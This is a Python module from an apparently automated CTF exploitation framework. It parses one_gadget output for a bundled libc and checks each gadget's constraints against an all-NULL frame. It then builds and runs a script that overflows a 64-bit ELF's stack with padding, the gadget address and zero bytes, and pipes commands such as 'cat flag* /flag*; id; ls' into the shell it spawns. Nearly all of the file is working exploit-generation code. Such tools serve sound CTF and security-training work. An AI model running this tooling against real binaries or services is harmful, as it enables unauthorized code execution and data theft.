"""Constraint-checked one_gadget (execve("/bin/sh")).

The scarce-frame fallback for the ret2libc family: when the bounded call sink
leaves fewer than four usable stack slots (the 4-slot system() chain does not
fit) or capa shows a seccomp signal, a single one_gadget candidate may still
work. Candidates come ONLY from bundled one_gadget tool output passed via
companions ("one_gadget" key, the tool's stdout); none are fabricated, so a
missing or candidate-less bundle declines with the reason text.

Each candidate's printed constraints are parsed and checked against a synthetic
all-NULL frame; unrecognized constraint forms count as unsatisfied. At runtime
the payload pads the stack after the gadget slot with zero bytes so
rsp-relative NULL constraints have a chance to hold.
"""

from __future__ import annotations

import json
import re
import struct
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.autopwn.runner import extract_flags, run_script, target_kind
from triage_web.autopwn.strat_rop_syscall import (
    _DEFAULT_PATTERN,
    OFFSET_MAX,
    OFFSET_MIN,
    OFFSET_STEP,
    _exec_loads,
)
from triage_web.autopwn.strat_smc import _phdrs

FNAMES = ("flag.txt", "flag", "/flag", "/flag.txt")
CMDS = b"cat flag* /flag* 2>/dev/null; id; ls\n"
# zero padding laid down after the gadget slot in every runtime payload
NULL_ZONE = 0x80

_CAND_RE = re.compile(r"^0x([0-9a-fA-F]+)\s+execve\(", re.MULTILINE)
# "rsp+0x40" or "[rsp+0x40]" style stack-slot constraint
_CONSTR_OFF_RE = re.compile(r"(?:rsp\s*\+\s*|\[\s*rsp\s*\+\s*)(0x[0-9a-fA-F]+)")
_CONSTR_NULL_RE = re.compile(r"==\s*NULL\b")


# ---------------------------------------------------------------------------
# pure core: candidate parsing + constraint model
# ---------------------------------------------------------------------------


@dataclass
class OneGadget:
    addr: int
    constraints: list[str] = field(default_factory=list)  # verbatim tool output lines


def parse_one_gadgets(text: str) -> list[OneGadget]:
    """Parse one_gadget tool stdout.

    Candidate lines look like ``0x4f2c5 execve("/bin/sh", r15, r12)``; the
    constraint lines are the indented lines that follow until the next
    candidate, skipping the tool's ``constraints:`` header and blank lines.
    Unknown constraint shapes are kept verbatim (the synthetic check fails
    them, honestly).
    """
    lines = text.splitlines()
    starts = [text[: m.start()].count("\n") for m in _CAND_RE.finditer(text)]
    gadgets: list[OneGadget] = []
    for i, start_ln in enumerate(starts):
        stop_ln = starts[i + 1] if i + 1 < len(starts) else len(lines)
        constraints = [
            ln.strip()
            for ln in lines[start_ln + 1 : stop_ln]
            if ln.strip() and ln.strip() != "constraints:" and ln[:1] in (" ", "\t")
        ]
        gadgets.append(OneGadget(addr=int(_CAND_RE.match(lines[start_ln]).group(1), 16), constraints=constraints))
    return gadgets


def synthetic_frame(size: int = 0x200) -> bytes:
    """All-NULL scratch frame the rsp-offset constraints are checked against."""
    return bytes(size)


def unsatisfied_constraints(gadget: OneGadget, frame: bytes | None = None, rsp: int = 0) -> list[str]:
    """Constraint lines the synthetic frame does not satisfy.

    Recognized forms: a stack-slot NULL condition carrying an ``rsp+0xNN``
    offset (checked against the frame's NULL zone) and bare ``== NULL``
    conditions on other operands (satisfied by the all-NULL frame). Any other
    form is reported unsatisfied - honest by default.
    """
    frame = synthetic_frame() if frame is None else frame
    bad = []
    for line in gadget.constraints:
        m = _CONSTR_OFF_RE.search(line)
        if m:
            off = int(m.group(1), 16)
            lo = rsp + off
            hi = lo + 8
            ok = rsp >= 0 and hi <= len(frame) and not any(frame[lo:hi])
        elif _CONSTR_NULL_RE.search(line):
            ok = True  # register/pointer-only NULL condition; the frame is all zero
        else:
            ok = False
        if not ok:
            bad.append(line)
    return bad


def satisfying(gadgets: list[OneGadget], frame: bytes | None = None, rsp: int = 0) -> list[OneGadget]:
    """Candidates with every printed constraint met on the synthetic frame."""
    return [g for g in gadgets if not unsatisfied_constraints(g, frame, rsp)]


# ---------------------------------------------------------------------------
# solve
# ---------------------------------------------------------------------------


@dataclass
class OneGadgetResult:
    ok: bool = False
    flag: str | None = None
    reason: str = ""
    log: list[str] = field(default_factory=list)
    candidate: int | None = None
    script: str = ""


_SCRIPT_IMPORTS = "import json, os, re, subprocess, sys, tempfile, time"

_SCRIPT_BODY = """
def attempt(payload, cmds):
    proc = subprocess.Popen(
        [EXE],
        stdin=subprocess.PIPE,
        stdout=open(OUT, "wb"),
        stderr=subprocess.STDOUT,
        cwd=WORK,
    )
    try:
        time.sleep(0.3)
        try:
            proc.stdin.write(payload)
            proc.stdin.flush()
        except OSError:
            pass
        time.sleep(0.3)
        try:
            proc.stdin.write(cmds)
            proc.stdin.flush()
            proc.stdin.close()
        except OSError:
            pass
        try:
            proc.wait(timeout=3.0)
        except subprocess.TimeoutExpired:
            pass
        try:
            proc.kill()
        except OSError:
            pass
        proc.wait()
        with open(OUT, "rb") as fh:
            return fh.read()
    finally:
        try:
            proc.kill()
        except OSError:
            pass


def p64(v):
    return v.to_bytes(8, "little")


def run_all():
    if not os.access(EXE, os.X_OK):
        try:
            os.chmod(EXE, 0o755)
        except OSError:
            pass
    for cand in CANDS:
        for off in OFFSETS:
            if time.monotonic() > DEADLINE:
                return None
            # zero bytes after the gadget slot: rsp-relative NULL constraints
            # read this zone, not the usual AAAA padding
            payload = b"A" * off + p64(cand) + b"\\x00" * NULLZONE
            out = attempt(payload, CMDS)
            text = out.decode("utf-8", "replace")
            if text:
                sys.stdout.write(text)
                sys.stdout.flush()
            hit = re.search(PATTERN, text)
            if hit:
                return {"candidate": cand, "offset": off, "flag": hit.group(0)}
    return None


hit = run_all()
if hit:
    sys.stdout.write("OG-HIT " + json.dumps(hit) + "\\n")
else:
    sys.stdout.write("OG-MISS\\n")
"""


def _build_script(exe: str, work: str, pattern: str, cands: list[int], budget: float) -> str:
    head = [
        _SCRIPT_IMPORTS,
        f"EXE = {exe!r}",
        f"WORK = {work!r}",
        f"PATTERN = {pattern!r}",
        f"CANDS = {cands!r}",
        f"NULLZONE = {NULL_ZONE:#x}",
        f"CMDS = {CMDS!r}",
        f"OFFSETS = {list(range(OFFSET_MIN, OFFSET_MAX + 1, OFFSET_STEP))!r}",
        "OUT = tempfile.NamedTemporaryFile(prefix='ogout_', suffix='.bin', delete=False).name",
        f"DEADLINE = time.monotonic() + {max(5.0, budget - 10.0):.1f}",
    ]
    return "\n".join(head) + "\n" + _SCRIPT_BODY


def _needs_retry(out: bytes, proc) -> bool:
    """True when the run crashed before printing any verdict marker."""
    text = out.decode("utf-8", "replace")
    if "OG-MISS" in text or "OG-HIT" in text:
        return False
    return proc.runnable and not proc.timed_out


def solve_one_gadget(
    path: str,
    *,
    flag_pattern: str | None = None,
    timeout: float = 120.0,
    companions: dict | None = None,
) -> OneGadgetResult:
    res = OneGadgetResult()
    if target_kind(path) != "elf":
        res.reason = "not an ELF target"
        return res
    try:
        raw = Path(path).read_bytes()
    except OSError as exc:
        res.reason = f"unreadable target: {exc}"
        return res
    if raw[:4] != b"\x7fELF" or raw[4] != 2:
        res.reason = "not a 64-bit ELF"
        return res
    e_machine = struct.unpack_from("<H", raw, 0x12)[0]
    if e_machine != 62:
        res.reason = f"unsupported machine for one_gadget: e_machine={e_machine}"
        return res
    if not _exec_loads(_phdrs(raw)):
        res.reason = "no executable segment"
        return res

    companions = companions or {}
    if not companions.get("libc"):
        res.reason = "no bundled libc identity: one_gadget candidates are unknown (fabricating them is out of scope)"
        return res
    bundled = parse_one_gadgets(companions.get("one_gadget") or "")
    cands = satisfying(bundled)
    if not cands:
        if not bundled:
            res.reason = (
                "one_gadget tool output missing or empty in companions: candidates are unknown "
                "(fabricating them is out of scope)"
            )
        else:
            details = "; ".join(f"{g.addr:#x}: {', '.join(unsatisfied_constraints(g)) or 'ok'}" for g in bundled)
            res.reason = (
                f"none of {len(bundled)} bundled candidate(s) satisfy their constraints on the synthetic "
                f"NULL frame: {details}"
            )
        return res
    res.log.append("candidates: " + ", ".join(f"{g.addr:#x} ({len(g.constraints)} constraints)" for g in cands))
    pattern = flag_pattern or _DEFAULT_PATTERN
    staged_dir = None
    try:
        from triage_web.autopwn.runner import stage_dummy_flag

        if not any((Path(path).parent / n).exists() for n in FNAMES):
            staged_dir = stage_dummy_flag(path, force=True)
            if staged_dir is not None:
                path = str(staged_dir / Path(path).name)
        exe = str(path)
        work = str(Path(path).resolve().parent)
        script = _build_script(exe, work, pattern, [g.addr for g in cands], timeout)
        res.script = script
        proc = run_script(script, timeout=timeout)
        out = proc.stdout + proc.stderr
        if _needs_retry(out, proc):
            res.log.append("run output carried no verdict marker; one retry with the same script")
            proc = run_script(script, timeout=timeout)
    finally:
        if staged_dir is not None:
            from triage_web import tmpstore as _ts

            _ts.discard(staged_dir)
    out = proc.stdout + proc.stderr
    flags = extract_flags(out, flag_pattern)
    hits = [ln for ln in out.decode("utf-8", "replace").splitlines() if ln.startswith("OG-HIT ")]
    if flags:
        res.ok = True
        res.flag = flags[0]
        if hits:
            meta = json.loads(hits[-1][7:])
            res.candidate = meta.get("candidate")
        return res
    tail = out.decode("utf-8", "replace")[-300:]
    if proc.timed_out:
        res.reason = f"local solve timed out after {timeout:.0f}s; output tail: {tail!r}"
    elif not proc.runnable:
        res.reason = f"solver script could not run: {proc.text[:200]}"
    else:
        res.reason = f"no bundled candidate produced a shell locally; output tail: {tail!r}"
    return res
